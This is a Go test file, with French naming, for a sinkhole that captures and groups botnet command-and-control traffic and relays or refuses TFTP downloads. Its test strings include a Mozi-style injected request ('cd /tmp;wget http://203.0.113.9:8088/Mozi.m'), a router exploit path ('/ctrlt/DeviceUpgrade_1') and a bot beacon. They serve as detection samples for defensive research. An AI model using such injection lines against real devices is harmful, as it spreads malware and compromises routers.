// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package puits

import (
	"bytes"
	"encoding/binary"
	"encoding/json"
	"net"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
	"unsafe"
)

func TestSignatureC2(t *testing.T) {
	cas := map[string]string{
		"POST /ctrlt/DeviceUpgrade_1 HTTP/1.1\r\nHost: 198.51.100.7:37215\r\n": "POST /ctrlt/DeviceUpgrade_1",
		"GET /shell?cd+/tmp;wget+http://203.0.113.9:8088/Mozi.m HTTP/1.1\r\n":  "GET /shell?cd+/tmp;wget+http://<ip>/Mozi.m",
		"\x00\x00\x00\x01BOTID": "hex:00000001424f5449",
		"":                      "(vide)",
	}
	for in, att := range cas {
		if g := SignatureC2([]byte(in)); g != att {
			t.Errorf("%q : %q, attendu %q", in, g, att)
		}
	}
	if g := SignatureC2([]byte(strings.Repeat("A", 500))); len(g) != SignatureMax {
		t.Errorf("longueur %d", len(g))
	}
}

// Terrain 08/12 : au-delà de C2FichiersMax, plus de fichier c2/, mais chaque flux reste compté et regroupé.
func TestC2GroupesAuDelaDuPlafondDeFichiers(t *testing.T) {
	b := nouveauBanc(t, "p-c2g")
	total := C2FichiersMax + 15
	for i := 0; i < total; i++ {
		c, err := net.Dial("tcp4", b.p.Lies["autre-tcp"].String())
		if err != nil {
			t.Fatal(err)
		}
		if i%3 == 0 {
			c.Write([]byte("\x00\x00\x00\x01BOTID"))
		} else {
			c.Write([]byte("POST /ctrlt/DeviceUpgrade_1 HTTP/1.1\r\nHost: 10.101.0.9\r\n\r\n"))
		}
		c.Close()
	}
	attendreLignes(t, b.p, "p-c2g", total)
	ch := filepath.Join(b.p.Etat, "passages", "p-c2g", FichierC2Groupes)
	var r struct {
		Format  string     `json:"format"`
		Total   int64      `json:"total"`
		Groupes []GroupeC2 `json:"groupes"`
	}
	for i := 0; i < 50; i++ {
		brut, _ := os.ReadFile(ch)
		if json.Unmarshal(brut, &r) == nil && r.Total == int64(total) {
			break
		}
		time.Sleep(100 * time.Millisecond)
	}
	if r.Format != FormatC2Groupes || r.Total != int64(total) || len(r.Groupes) != 2 {
		t.Fatalf("groupes : %+v", r)
	}
	if r.Groupes[0].Signature != "POST /ctrlt/DeviceUpgrade_1" || r.Groupes[0].Flux != int64(total-(total+2)/3) ||
		r.Groupes[1].Flux != int64((total+2)/3) || r.Groupes[0].Destinations != 1 || len(r.Groupes[0].Exemples) != 1 {
		t.Fatalf("groupes : %+v", r.Groupes)
	}
	m, _ := filepath.Glob(filepath.Join(b.p.Etat, "passages", "p-c2g", "c2", "*.bin"))
	if len(m) != C2FichiersMax {
		t.Fatalf("%d fichiers c2", len(m))
	}
}

// La marque posée par nft (ip daddr, ordre de l'hôte) redonne l'adresse d'origine du datagramme.
func TestOrigineMarque(t *testing.T) {
	v := make([]byte, 4)
	binary.NativeEndian.PutUint32(v, 0xCB007109) // 203.0.113.9
	oob := make([]byte, syscall.CmsgSpace(4))
	h := (*syscall.Cmsghdr)(unsafePtr(oob))
	h.Level, h.Type = syscall.SOL_SOCKET, syscall.SO_MARK
	h.SetLen(syscall.CmsgLen(4))
	copy(oob[syscall.CmsgLen(0):], v)
	if a, ok := origineMarque(oob); !ok || a != netip.MustParseAddr("203.0.113.9") {
		t.Fatalf("%v %v", a, ok)
	}
	if _, ok := origineMarque(nil); ok {
		t.Fatal("sans marque")
	}
}

// mappeUDP : la sortie UDP du puits vers 203.0.113.9 aboutit au faux serveur local (et ses réponses en reviennent).
type mappeUDP struct {
	net.PacketConn
	public netip.Addr
}

func (m *mappeUDP) WriteTo(b []byte, a net.Addr) (int, error) {
	u := *a.(*net.UDPAddr)
	u.IP = net.IPv4(127, 0, 0, 1)
	return m.PacketConn.WriteTo(b, &u)
}

func (m *mappeUDP) ReadFrom(b []byte) (int, net.Addr, error) {
	n, a, err := m.PacketConn.ReadFrom(b)
	if u, ok := a.(*net.UDPAddr); ok {
		v := *u
		v.IP = m.public.AsSlice()
		a = &v
	}
	return n, a, err
}

// #4574 : TFTP vers une adresse littérale (aucune question DNS) : relayé vers cette adresse, comme FTP.
func TestTFTPAdresseLitteraleRelayee(t *testing.T) {
	public := netip.MustParseAddr("203.0.113.9")
	charge := bytes.Repeat([]byte("L"), 700)
	b := nouveauBancAvec(t, "p-tftp-ip", func(b *banc) {
		b.p.Garde = func(a netip.Addr) bool { return a == public }
		b.p.OrigUDP = func([]byte) (netip.Addr, bool) { return public, true }
		b.p.PortsAmont["tftp"] = fauxTFTP(t, charge)
		b.p.ComposerUDP = func() (net.PacketConn, error) {
			pc, err := net.ListenPacket("udp4", "127.0.0.1:0")
			return &mappeUDP{PacketConn: pc, public: public}, err
		}
	})
	autoriserRelais(t, b.p, "p-tftp-ip", urlAutorisee{Schema: "tftp", Hote: "203.0.113.9", Port: 69, Nom: "mozi.m", Chemin: "/mozi.m"})
	recu := lireTFTP(t, b, "mozi.m")
	if !bytes.Equal(recu, charge) {
		t.Fatalf("%d octets", len(recu))
	}
	l := attendreLignes(t, b.p, "p-tftp-ip", 1)
	if l[0].Verdict != "relaye" || l[0].Dest != "203.0.113.9/mozi.m" || l[0].Octets != 700 {
		t.Fatalf("%+v", l)
	}
}

// Adresse littérale privée : refus avec sa raison (adresse_non_publique), jamais « puits » sans tentative.
func TestTFTPAdresseLitteralePriveeRefusee(t *testing.T) {
	b := nouveauBancAvec(t, "p-tftp-priv", func(b *banc) {
		b.p.OrigUDP = func([]byte) (netip.Addr, bool) { return netip.MustParseAddr("192.168.1.5"), true }
	})
	autoriserRelais(t, b.p, "p-tftp-priv", urlAutorisee{Schema: "tftp", Hote: "192.168.1.5", Port: 69, Nom: "x"})
	c, _ := net.ListenPacket("udp4", "127.0.0.1:0")
	defer c.Close()
	c.WriteTo(append([]byte{0, 1}, "x\x00octet\x00"...), b.p.Lies["tftp"])
	l := attendreLignes(t, b.p, "p-tftp-priv", 1)
	if l[0].Verdict != "refuse" || l[0].Raison != "adresse_non_publique" || l[0].Dest != "192.168.1.5/x" {
		t.Fatalf("%+v", l)
	}
	// Adresse d'origine = le puits (le DNS a menti) : repli sur le dernier nom, ici aucun ⇒ puits.
	if g := b.p.cibleTFTP(netip.MustParseAddr("127.0.0.1"), netip.MustParseAddr(b.p.Adresse)); g != "" {
		t.Fatalf("cible %q", g)
	}
}

func lireTFTP(t *testing.T, b *banc, fichier string) []byte {
	t.Helper()
	c, _ := net.ListenPacket("udp4", "127.0.0.1:0")
	defer c.Close()
	c.SetDeadline(time.Now().Add(20 * time.Second))
	c.WriteTo(append(append([]byte{0, 1}, fichier...), "\x00octet\x00"...), b.p.Lies["tftp"])
	var recu []byte
	buf := make([]byte, 600)
	for {
		n, de, err := c.ReadFrom(buf)
		if err != nil {
			t.Fatalf("lecture : %v (%d octets)", err, len(recu))
		}
		if binary.BigEndian.Uint16(buf) != 3 {
			t.Fatalf("paquet %x", buf[:n])
		}
		recu = append(recu, buf[4:n]...)
		c.WriteTo([]byte{0, 4, buf[2], buf[3]}, de)
		if n < 4+512 {
			return recu
		}
	}
}

func unsafePtr(b []byte) unsafe.Pointer { return unsafe.Pointer(&b[0]) }
